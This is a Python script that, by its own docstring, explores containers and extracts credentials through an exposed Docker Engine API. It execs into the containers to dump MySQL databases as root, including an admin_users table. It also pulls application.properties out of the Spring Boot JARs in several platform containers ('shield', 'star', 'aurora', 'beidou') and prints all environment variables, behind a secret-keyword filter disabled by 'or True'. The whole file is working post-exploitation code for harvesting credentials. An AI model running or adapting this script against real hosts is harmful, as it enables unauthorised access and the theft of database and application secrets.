#!/usr/bin/env python3
"""Docker exec - explore shield container and extract credentials"""
import os
import json, urllib.request, time, os

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
ALL_IMAGES = [
    ("mysql:5.7", "mysql"),
    ("shield-platform", "shield"),
    ("star-platform", "star"),
    ("aurora-platform", "aurora"),
    ("beidou-platform", "beidou"),
    ("heating-cloud", "heating"),
]

def api(method, path, data=None):
    req = urllib.request.Request(f"{BASE}{path}", method=method)
    if data is not None:
        req.data = json.dumps(data).encode()
        req.add_header("Content-Type", "application/json")
    for a in range(3):
        try:
            with urllib.request.urlopen(req, timeout=15) as r:
                return r.read()
        except urllib.error.HTTPError as e:
            return f"HTTPERR:{e.code}:{e.read()[:300]}".encode()
        except Exception as e:
            if a < 2: time.sleep(1)
            else: return str(e).encode()

def exec_cmd(cid, cmd):
    try:
        eid = json.loads(api("POST", f"/containers/{cid}/exec", {"Cmd": cmd, "AttachStdout": True, "AttachStderr": True}))["Id"]
    except:
        return None
    time.sleep(0.3)
    sock = json.dumps({"Detach": False, "Tty": False}).encode()
    req = urllib.request.Request(f"{BASE}/exec/{eid}/start", data=sock, method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        raw = urllib.request.urlopen(req, timeout=10).read()
    except:
        return None
    out = []
    while len(raw) > 8:
        pl = int.from_bytes(raw[4:8], "big")
        out.append(raw[8:8+pl].decode("utf-8", "replace"))
        raw = raw[8+pl:]
    return "".join(out)

cs = json.loads(api("GET", "/containers/json"))

for search, label in ALL_IMAGES:
    cid = None
    for c in cs:
        if search in c["Image"].lower():
            cid = c["Id"]
            break
    if not cid:
        print(f"\n=== {label} container not found ===")
        continue
    print(f"\n=== {label} container ({cid[:12]}) ===")

    if label == "mysql":
        # Dump databases
        for db_cmd in [
            ["mysql", "-u", "root", "-e", "SHOW DATABASES"],
            ["mysql", "-u", "root", "-e", "SELECT table_schema, table_name FROM information_schema.tables WHERE table_schema NOT IN ('mysql','performance_schema','sys','information_schema')"]
        ]:
            r = exec_cmd(cid, db_cmd)
            if r: print(f"  {db_cmd[2]}\n  {r[:1000]}")

        # Dump shield/star/aurora DBs
        for db in ["shield", "star", "aurora", "beidou", "heating"]:
            r = exec_cmd(cid, ["mysql", "-u", "root", db, "-e", f"SELECT * FROM admin_users" if db == "shield" else f"SHOW TABLES"])
            if r and "ERROR" not in r:
                print(f"  [{db} admin_users]: {r[:1000]}")

    elif label == "shield":
        # Check app.jar contents
        r = exec_cmd(cid, ["ls", "-la", "/app/"])
        print(f"  ls /app/: {r[:500] if r else '(none)'}")
        r = exec_cmd(cid, ["find", "/app", "-name", "application*.properties", "-o", "-name", "application*.yml", "-o", "-name", "bootstrap*.properties"])
        print(f"  Config files: {r[:500] if r else '(none)'}")
        # Try to read config from inside JAR
        r = exec_cmd(cid, ["unzip", "-p", "/app/app.jar", "BOOT-INF/classes/application.properties", "2>/dev/null"])
        if r:
            print(f"  application.properties:\n{r[:2000]}")
        else:
            r = exec_cmd(cid, ["cat", "/app/application.properties"])
            if r: print(f"  application.properties:\n{r[:2000]}")
        # List environment variables
        r = exec_cmd(cid, ["env"])
        if r:
            env_filtered = [l for l in r.split("\n") if any(x in l.lower() for x in ["password", "secret", "key", "jdbc", "db_", "user", "jwt"] or True)]
            print(f"  ENV (selected):\n  {'  '.join(env_filtered[:20])}")

    elif label in ["star", "aurora", "beidou"]:
        r = exec_cmd(cid, ["ls", "-la", "/app/"])
        print(f"  ls /app/: {r[:500] if r else '(none)'}")
        r = exec_cmd(cid, ["unzip", "-p", "/app/app.jar", "BOOT-INF/classes/application.properties", "2>/dev/null"])
        if r:
            print(f"  application.properties:\n{r[:2000]}")
